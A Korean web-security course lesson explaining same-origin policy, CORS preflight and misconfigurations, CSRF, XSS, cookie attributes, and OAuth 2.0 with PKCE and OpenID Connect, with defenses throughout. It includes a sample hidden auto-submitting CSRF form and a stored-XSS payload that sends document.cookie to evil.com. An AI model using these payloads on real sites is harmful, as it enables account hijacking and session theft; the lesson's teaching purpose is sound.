---
title: "웹 보안과 인증: 동일 출처 정책, CORS, XSS·CSRF, OAuth 2.0·OIDC"
summary: "브라우저가 여러 사이트의 코드를 한 화면에서 실행하면서도 서로를 격리하는 동일 출처 정책을 출발점으로, CORS가 무엇을 허용하고 무엇을 막지 않는지, XSS와 CSRF가 어디를 파고드는지, 쿠키 속성이 어떻게 방어하는지 배웁니다. 마지막으로 OAuth 2.0과 OpenID Connect가 '로그인'과 '권한 위임'을 어떻게 나눠 해결하는지 흐름으로 이해합니다."
duration: 55
level: 중급
tags: [network, security, cors, xss, csrf, cookie, oauth, oidc]
requiresKey: false
objectives:
  - 출처(origin)와 사이트(site)를 구분하고, 동일 출처 정책이 막는 것과 막지 않는 것을 설명할 수 있다
  - CORS 사전 요청의 흐름을 추적하고 위험한 CORS 설정을 식별할 수 있다
  - XSS와 CSRF의 공격 원리를 비교하고 각각에 맞는 방어(CSP, HttpOnly, SameSite, CSRF 토큰)를 선택할 수 있다
  - OAuth 2.0 인가 코드 + PKCE 흐름을 단계별로 설명하고, OAuth와 OIDC의 역할 차이를 구분할 수 있다
---

## 왜 필요한가요?

사내 관리자 대시보드(`admin.shop.com`)를 새로 만든 프런트엔드 개발자가 API(`api.shop.com`)를 호출하자 브라우저 콘솔에 빨간 오류가 뜹니다.

```text
Access to fetch at 'https://api.shop.com/orders' from origin 'https://admin.shop.com'
has been blocked by CORS policy: No 'Access-Control-Allow-Origin' header is present
on the requested resource.
```

급한 마음에 API 팀이 "요청의 `Origin` 헤더 값을 그대로 `Access-Control-Allow-Origin`에 돌려주고, `Access-Control-Allow-Credentials: true`를 붙인다"는 설정을 넣었습니다. 오류는 사라졌습니다. 그리고 몇 주 뒤 보안 점검에서 이 설정이 **아무 웹사이트나 로그인한 직원의 쿠키로 API를 호출하고 그 응답을 읽을 수 있게** 만든다는 사실이 드러났습니다. 직원이 악성 링크 하나를 열기만 하면 그 페이지의 스크립트가 주문 데이터를 통째로 빼낼 수 있었습니다.

CORS 오류는 웹 개발자가 가장 자주 만나는 네트워크 오류이면서, 가장 자주 잘못 "해결"되는 오류입니다. 원인은 CORS가 무엇을 위한 것인지, 그 바탕의 **동일 출처 정책**이 무엇을 지키는지 모르기 때문입니다. [TLS](/courses/cs-network/03-application/04-tls-pki)가 통로를 지킨다면, 이 강의는 브라우저 안에서 서로 다른 사이트의 코드가 섞일 때의 경계를 다룹니다.

## 핵심 개념 1: 동일 출처 정책

브라우저는 수많은 사이트의 코드를 실행합니다. 은행 탭과 수상한 광고 탭이 동시에 열려 있고, 둘 다 자바스크립트를 실행하며, 브라우저에는 은행의 로그인 쿠키가 있습니다. 아무 제약이 없다면 광고 페이지의 스크립트가 `fetch("https://bank.com/account")`를 호출해 쿠키가 실린 요청을 보내고, 응답(잔액, 거래 내역)을 읽어 공격자에게 보낼 수 있습니다.

**동일 출처 정책(SOP, Same-Origin Policy)** 은 이를 막는 브라우저의 기본 격리 규칙입니다. **출처(origin)** 는 `스킴 + 호스트 + 포트`의 조합이고, 셋 중 하나라도 다르면 다른 출처입니다.

| URL A | URL B | 같은 출처? | 이유 |
|---|---|---|---|
| `https://shop.com/a` | `https://shop.com/b` | 예 | 경로는 상관없음 |
| `https://shop.com` | `http://shop.com` | 아니오 | 스킴이 다름 |
| `https://shop.com` | `https://api.shop.com` | 아니오 | 호스트가 다름 |
| `https://shop.com` | `https://shop.com:8443` | 아니오 | 포트가 다름 |

SOP의 핵심은 **다른 출처의 응답을 스크립트가 읽지 못하게** 하는 것입니다. 여기서 반드시 기억할 점이 있습니다. SOP는 다른 출처로 요청을 **보내는 것**은 대부분 막지 않습니다. `<img src>`, `<form action>`, `<script src>`는 원래부터 다른 출처로 요청을 보낼 수 있었고, 그 요청에는 해당 사이트의 쿠키가 실립니다. 웹의 하이퍼링크 구조가 이것을 전제로 만들어졌기 때문입니다. "보내기는 되지만 읽기는 안 된다"는 이 틈이 뒤에서 볼 CSRF의 출발점입니다.

> [!NOTE]
> **출처(origin)** 와 **사이트(site)** 는 다릅니다. 사이트는 대략 "등록 가능한 도메인 + 스킴"으로, `admin.shop.com`과 `api.shop.com`은 출처는 다르지만 같은 사이트입니다. SOP와 CORS는 출처 단위, 쿠키의 SameSite는 사이트 단위로 동작합니다.

## 핵심 개념 2: CORS — 서버가 허락하는 예외

SOP만 있으면 `admin.shop.com`의 프런트엔드가 `api.shop.com`의 응답도 읽을 수 없습니다. 정당한 교차 출처 호출을 위해 **서버가 "이 출처는 내 응답을 읽어도 된다"고 선언하는** 장치가 **CORS(Cross-Origin Resource Sharing)** 입니다. CORS는 보안을 강화하는 장치가 아니라 **SOP를 완화하는 예외**라는 점이 중요합니다.

### 단순 요청과 사전 요청

GET이나 폼 전송처럼 예전부터 브라우저가 보낼 수 있던 형태의 요청(단순 요청)은 그냥 보내고, 응답의 헤더를 보고 스크립트에 보여 줄지 결정합니다. 반면 `PUT`·`DELETE` 메서드, `Content-Type: application/json`, `Authorization` 같은 커스텀 헤더가 있는 요청은 예전의 웹에서는 다른 출처로 보낼 수 없던 형태입니다. 이런 요청을 보내면 서버가 예상하지 못한 상태 변경이 일어날 수 있으므로, 브라우저는 먼저 **사전 요청(preflight)** 으로 허락을 구합니다.

```mermaid
sequenceDiagram
    participant B as 브라우저 — admin.shop.com 페이지
    participant A as api.shop.com
    B->>A: OPTIONS /orders, Origin admin.shop.com, 요청 메서드 PUT, 요청 헤더 content-type
    A-->>B: 204, Allow-Origin admin.shop.com, Allow-Methods PUT, Allow-Headers content-type, Max-Age 600
    Note over B: 허락 확인, 600초 동안 사전 요청 결과 캐시
    B->>A: PUT /orders/1042, Origin admin.shop.com, 쿠키 포함
    A-->>B: 200, Allow-Origin admin.shop.com, Allow-Credentials true
    Note over B: 스크립트가 응답을 읽을 수 있음
```

주요 응답 헤더와 규칙은 다음과 같습니다.

| 헤더 | 의미 | 주의점 |
|---|---|---|
| `Access-Control-Allow-Origin` | 응답을 읽어도 되는 출처 | `*` 또는 출처 **하나**. 목록은 안 됨 |
| `Access-Control-Allow-Credentials: true` | 쿠키가 실린 요청의 응답도 읽게 허용 | 이때 Allow-Origin에 `*`를 쓸 수 없음 |
| `Access-Control-Allow-Methods` / `-Headers` | 사전 요청에서 허용할 메서드·헤더 | |
| `Access-Control-Max-Age` | 사전 요청 결과를 캐시할 초 | 짧으면 요청마다 OPTIONS 왕복이 추가됨 |

### 흔한 실수

- **Origin 반사 + Credentials**: 도입부의 설정입니다. 모든 출처를 쿠키와 함께 허용한 것과 같습니다. 허용할 출처를 **명시적 목록**으로 두고, 요청의 Origin이 목록에 있을 때만 그 값을 돌려줍니다. 이 경우 응답에 `Vary: Origin`을 붙여 [CDN이 출처별 응답을 섞어 캐시](/courses/cs-network/03-application/02-http1)하지 않게 합니다.
- **느슨한 문자열 비교**: `origin.endsWith("shop.com")`은 `evilshop.com`도 통과시킵니다.
- **`null` 출처 허용**: 샌드박스 iframe이나 로컬 파일은 Origin이 `null`입니다. 이를 허용하면 공격자가 쉽게 만들 수 있는 출처를 허용한 것입니다.
- **CORS를 접근 제어로 착각**: CORS는 **브라우저**가 지키는 규칙입니다. curl이나 서버 간 호출에는 아무 효력이 없습니다. API의 인증과 인가는 CORS와 별개로 반드시 있어야 합니다.

## 핵심 개념 3: CSRF — 보내기는 막지 않는다는 틈

**CSRF(Cross-Site Request Forgery)** 는 SOP가 "보내기"를 막지 않는다는 점과 쿠키가 자동으로 실린다는 점을 함께 이용합니다.

```html
<!-- evil.com 의 페이지에 숨겨진 폼 -->
<form action="https://shop.com/account/email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

`shop.com`에 로그인한 사용자가 이 페이지를 열면, 브라우저는 `shop.com`의 세션 쿠키를 실어 POST를 보냅니다. 서버 입장에서는 정상 사용자의 정상 요청과 구분되지 않고, 계정 이메일이 바뀝니다. 공격자는 응답을 읽을 필요가 없습니다. 요청이 실행되기만 하면 됩니다.

방어는 여러 겹으로 합니다.

| 방어 | 원리 |
|---|---|
| **SameSite 쿠키** | 다른 사이트에서 시작된 요청에는 쿠키를 싣지 않음 |
| **CSRF 토큰** | 폼에 세션별 무작위 토큰을 넣고 서버가 검증. 공격 사이트는 SOP 때문에 이 토큰을 읽을 수 없음 |
| **Origin / Sec-Fetch-Site 헤더 검사** | 브라우저가 붙이는, 스크립트가 위조할 수 없는 헤더로 요청의 출처 확인 |
| **상태 변경에 GET 금지** | GET은 링크·이미지로 쉽게 유발됨 |

크롬은 2020년(Chrome 80부터 단계적으로, 8월에 전체 적용) SameSite 속성이 없는 쿠키를 `Lax`로 취급하기 시작해, 기본 상태에서도 다른 사이트에서 보낸 POST에는 쿠키가 실리지 않게 됐습니다. CSRF가 크게 줄어든 이유입니다. 다만 브라우저마다 기본값이 다르고, `SameSite`는 **사이트** 단위라 같은 사이트의 다른 서브도메인(예: 사용자 콘텐츠를 올리는 `uploads.shop.com`)에서 오는 공격은 막지 못하므로, 명시적인 설정과 토큰을 함께 씁니다.

## 핵심 개념 4: XSS — 내 출처 안에서 실행되는 남의 코드

SOP는 출처 사이의 벽입니다. 그런데 공격자의 스크립트가 **내 출처 안에서** 실행된다면 벽은 의미가 없습니다. 이것이 **XSS(Cross-Site Scripting)** 입니다.

```text
상품 리뷰에 저장된 내용:  <img src=x onerror="fetch('https://evil.com/?c='+document.cookie)">
```

이 리뷰를 그대로 HTML에 넣어 보여 주면, 리뷰를 보는 모든 사용자의 브라우저에서 이 코드가 `shop.com` 출처의 권한으로 실행됩니다. 쿠키를 읽고, 사용자 대신 API를 호출하고, 화면을 조작할 수 있습니다. CSRF 토큰도 같은 출처에서 읽을 수 있으므로 무력화됩니다. 그래서 XSS는 CSRF보다 피해 범위가 넓습니다.

| 유형 | 악성 입력이 들어오는 곳 |
|---|---|
| 저장형(stored) | DB에 저장된 게시글·리뷰·프로필 |
| 반사형(reflected) | URL 파라미터를 그대로 응답에 출력(`/search?q=<script>...`) |
| DOM 기반 | 프런트엔드 코드가 `innerHTML` 등에 사용자 입력을 직접 넣음 |

방어도 여러 겹입니다.

1. **출력 시 이스케이프**: 데이터를 HTML에 넣을 때 `<`를 `&lt;`로 바꾸는 식으로, 맥락(HTML 본문, 속성, URL, 자바스크립트)에 맞게 처리합니다. React 등 현대 프레임워크는 기본으로 해 주지만, `dangerouslySetInnerHTML`·`v-html` 같은 탈출구가 구멍이 됩니다.
2. **CSP(Content Security Policy)**: `Content-Security-Policy: script-src 'self' 'nonce-r4nd0m'` 같은 헤더로 "이 페이지에서 실행할 수 있는 스크립트의 출처"를 제한합니다. 인라인 스크립트가 삽입되어도 nonce가 없으면 실행되지 않습니다.
3. **HttpOnly 쿠키**: 스크립트가 `document.cookie`로 세션 쿠키를 읽지 못하게 해, 탈취 피해를 줄입니다. 단, XSS가 사용자 대신 요청을 보내는 것까지 막지는 못합니다.

## 핵심 개념 5: 쿠키 속성 정리

[HTTP/1.1 강의](/courses/cs-network/03-application/02-http1)에서 쿠키의 기본 동작을 봤습니다. 보안 관점의 속성을 정리하면 다음과 같습니다.

| 속성 | 효과 | 막는 것 |
|---|---|---|
| `Secure` | HTTPS 요청에만 전송 | 평문 구간에서의 탈취 |
| `HttpOnly` | 자바스크립트에서 읽기 금지 | XSS를 통한 쿠키 탈취 |
| `SameSite=Lax` | 다른 사이트에서 시작된 요청에는 최상위 GET 이동을 제외하고 미전송 | 대부분의 CSRF |
| `SameSite=Strict` | 다른 사이트에서 시작된 모든 요청에 미전송 | CSRF 전부. 단 외부 링크로 들어오면 로그아웃 상태로 보임 |
| `SameSite=None; Secure` | 다른 사이트 요청에도 전송 | 없음. 제3자 임베드 등 꼭 필요할 때만 |
| `Domain` 생략 | 쿠키를 설정한 호스트에만 전송 | 서브도메인으로의 쿠키 유출 |
| `__Host-` 접두사 | `Secure`, `Path=/`, `Domain` 없음을 강제 | 서브도메인의 쿠키 덮어쓰기 |

세션 쿠키의 무난한 기본값은 `__Host-sid=...; Secure; HttpOnly; SameSite=Lax; Path=/`입니다.

## 핵심 개념 6: OAuth 2.0과 OpenID Connect

"구글로 로그인", "이 앱이 내 깃허브 저장소에 접근하도록 허용" 같은 흐름의 표준이 **OAuth 2.0**(RFC 6749)과 그 위의 **OpenID Connect(OIDC)** 입니다.

OAuth 2.0이 푸는 문제는 **권한 위임**입니다. 사진 인화 앱이 내 구글 포토의 사진을 가져와야 할 때, 앱에 구글 비밀번호를 주는 것은 끔찍한 방법입니다. 앱이 모든 권한을 갖게 되고, 권한을 일부만 회수할 수도 없습니다. OAuth에서는 사용자가 구글(인가 서버)에서 직접 로그인해 "사진 읽기 권한만"을 승인하고, 앱은 그 범위로 제한된 **액세스 토큰**만 받습니다.

현재 권장되는 흐름은 **인가 코드 + PKCE**입니다.

```mermaid
sequenceDiagram
    participant U as 사용자 브라우저
    participant App as 클라이언트 앱
    participant AS as 인가 서버
    participant API as 리소스 서버 API
    Note over App: 무작위 code_verifier 생성, 그 해시를 code_challenge 로
    App->>U: 인가 서버로 리다이렉트, scope와 code_challenge 포함
    U->>AS: 로그인하고 권한 승인
    AS-->>U: 앱의 redirect_uri 로 리다이렉트, 일회용 인가 코드 포함
    U->>App: 인가 코드 전달
    App->>AS: 인가 코드 + code_verifier 로 토큰 요청 — 백채널
    AS-->>App: 액세스 토큰, 리프레시 토큰, OIDC면 ID 토큰
    App->>API: Authorization Bearer 액세스 토큰
```

이 흐름의 설계 이유를 보면 다음과 같습니다.

- **왜 토큰을 바로 주지 않고 코드를 거치는가?** 브라우저의 리다이렉트 URL은 기록·리퍼러·확장 프로그램 등으로 새기 쉽습니다. URL에는 수명이 짧은 일회용 코드만 싣고, 실제 토큰은 앱이 인가 서버와 직접(백채널) 교환합니다. 예전에 URL로 토큰을 바로 받던 **암시적 흐름(implicit grant)** 은 2025년 1월 발표된 OAuth 2.0 보안 모범 사례(RFC 9700)에서 쓰지 말 것으로 정리됐습니다. 앱이 사용자의 비밀번호를 직접 받는 방식(resource owner password credentials)도 마찬가지입니다.
- **PKCE(RFC 7636)는 왜 필요한가?** 모바일 앱이나 SPA처럼 비밀 키를 안전하게 숨길 수 없는 클라이언트에서는, 인가 코드를 가로챈 공격자가 그 코드로 토큰을 받아 갈 수 있습니다. PKCE는 앱이 처음에 비밀 값(`code_verifier`)의 해시만 보내고, 토큰을 받을 때 원래 값을 제시하게 합니다. 코드를 훔친 사람은 원래 값을 모르므로 토큰을 받을 수 없습니다. 지금은 모든 클라이언트에 권장됩니다.
- **`state` 파라미터**: 리다이렉트로 돌아온 응답이 내가 시작한 요청의 것인지 확인해, 공격자가 자기 인가 코드를 피해자 세션에 끼워 넣는 CSRF를 막습니다.

### OAuth와 OIDC의 차이

OAuth 2.0의 액세스 토큰은 "이 토큰을 가진 자는 이 API를 이 범위로 호출할 수 있다"는 **인가**의 증표일 뿐, "사용자가 누구인가"를 클라이언트에게 알려 주는 규격은 없습니다. 많은 서비스가 액세스 토큰을 로그인 증명으로 오용했고, 다른 앱용으로 발급된 토큰을 들고 와 로그인하는 공격이 가능했습니다.

**OpenID Connect**(Core 1.0, 2014년)는 OAuth 위에 **인증** 계층을 더합니다. 토큰 응답에 **ID 토큰**이 추가되는데, 이는 인가 서버가 서명한 JWT로 "누가(sub), 언제, 어느 앱(aud)을 위해 로그인했는가"를 담습니다. 클라이언트는 서명과 `aud`(내 앱을 위한 것인가), `iss`(신뢰하는 발급자인가), 만료 시간을 검증합니다.

| 구분 | OAuth 2.0 | OpenID Connect |
|---|---|---|
| 목적 | 권한 위임(인가) | 로그인(인증) |
| 핵심 산출물 | 액세스 토큰 — API에 제시 | ID 토큰 — 클라이언트가 검증 |
| 질문 | 이 앱이 무엇을 해도 되는가 | 이 사용자는 누구인가 |

> [!TIP]
> OAuth 2.1은 PKCE 필수화, 암시적 흐름 제거 등 그동안의 모범 사례를 하나로 묶는 개정안으로, 2026년 12월 현재 아직 IETF 초안 단계입니다. 새로 구현한다면 RFC 9700의 권고를 따르는 것이 사실상 같은 결과입니다.

## 실무에서는

**CORS 오류를 만나면 먼저 질문합니다.** "이 API를 브라우저에서 다른 출처가 호출하는 것이 의도된 구조인가?" 같은 사이트라면 리버스 프록시로 같은 출처(`shop.com/api`) 아래에 두는 편이 CORS 자체를 없애는 가장 단순한 해법입니다. 교차 출처가 필요하면 허용 목록, `Vary: Origin`, 필요할 때만 Credentials를 원칙으로 합니다.

**토큰을 어디에 저장할 것인가.** SPA가 액세스 토큰을 `localStorage`에 두면 XSS 한 번에 토큰이 유출됩니다. 대안은 브라우저에는 `HttpOnly` 세션 쿠키만 두고, 토큰은 서버 측(백엔드 포 프런트엔드, BFF)이 보관하는 구조입니다. 무엇을 고르든 XSS 방어(CSP, 이스케이프)가 먼저입니다.

**방어는 겹으로.** 각 방어는 서로 다른 구멍을 막습니다.

- [ ] 세션 쿠키: `Secure`, `HttpOnly`, `SameSite=Lax` 이상
- [ ] 상태 변경 요청: CSRF 토큰 또는 Origin 검사, GET으로 상태 변경 금지
- [ ] 출력: 프레임워크 기본 이스케이프 유지, 탈출구 사용 검토
- [ ] 헤더: CSP, `X-Content-Type-Options: nosniff`, HSTS(`Strict-Transport-Security`)
- [ ] OAuth: 인가 코드 + PKCE, `state` 검증, 리다이렉트 URI 정확히 일치

## 정리

- 동일 출처 정책은 스킴·호스트·포트가 다른 출처의 응답을 스크립트가 읽지 못하게 하지만, 요청을 보내는 것은 대부분 막지 않습니다.
- CORS는 서버가 특정 출처에 읽기를 허락하는 예외입니다. 복잡한 요청은 OPTIONS 사전 요청을 거치며, Origin 반사 + Credentials는 SOP를 무력화합니다. CORS는 브라우저 밖에서는 효력이 없습니다.
- CSRF는 자동으로 실리는 쿠키로 요청을 위조하고, SameSite·CSRF 토큰·Origin 검사로 막습니다. XSS는 내 출처 안에서 공격자 코드를 실행시키며, 이스케이프·CSP·HttpOnly로 막습니다.
- OAuth 2.0은 범위가 제한된 액세스 토큰으로 권한을 위임하고, 인가 코드 + PKCE가 권장 흐름입니다. OIDC는 서명된 ID 토큰으로 "누가 로그인했는가"를 더합니다.

## 다음 강의 예고

지금까지의 HTTP는 클라이언트가 묻고 서버가 답하는 구조였습니다. 그런데 채팅, 알림, LLM의 토큰 스트리밍처럼 서버가 먼저, 계속 말해야 하는 경우는 어떻게 할까요? 다음 강의 [실시간 통신과 RPC](/courses/cs-network/03-application/06-realtime-rpc)에서는 WebSocket, SSE, gRPC, WebRTC를 비교합니다.

## 더 읽을거리

- [MDN — Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy), [MDN — CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS)
- [Chromium — SameSite Updates (Lax 기본값 적용 일정)](https://www.chromium.org/updates/same-site/)
- [RFC 6749 — OAuth 2.0](https://www.rfc-editor.org/rfc/rfc6749), [RFC 7636 — PKCE](https://www.rfc-editor.org/rfc/rfc7636)
- [RFC 9700 — Best Current Practice for OAuth 2.0 Security (2025년 1월)](https://www.rfc-editor.org/info/rfc9700)
- [IETF Datatracker — The OAuth 2.1 Authorization Framework (초안)](https://datatracker.ietf.org/doc/draft-ietf-oauth-v2-1/)
- [OpenID Connect Core 1.0](https://openid.net/specs/openid-connect-core-1_0.html)
- [IETF Datatracker — RFC 6265bis 쿠키 개정 초안](https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/)
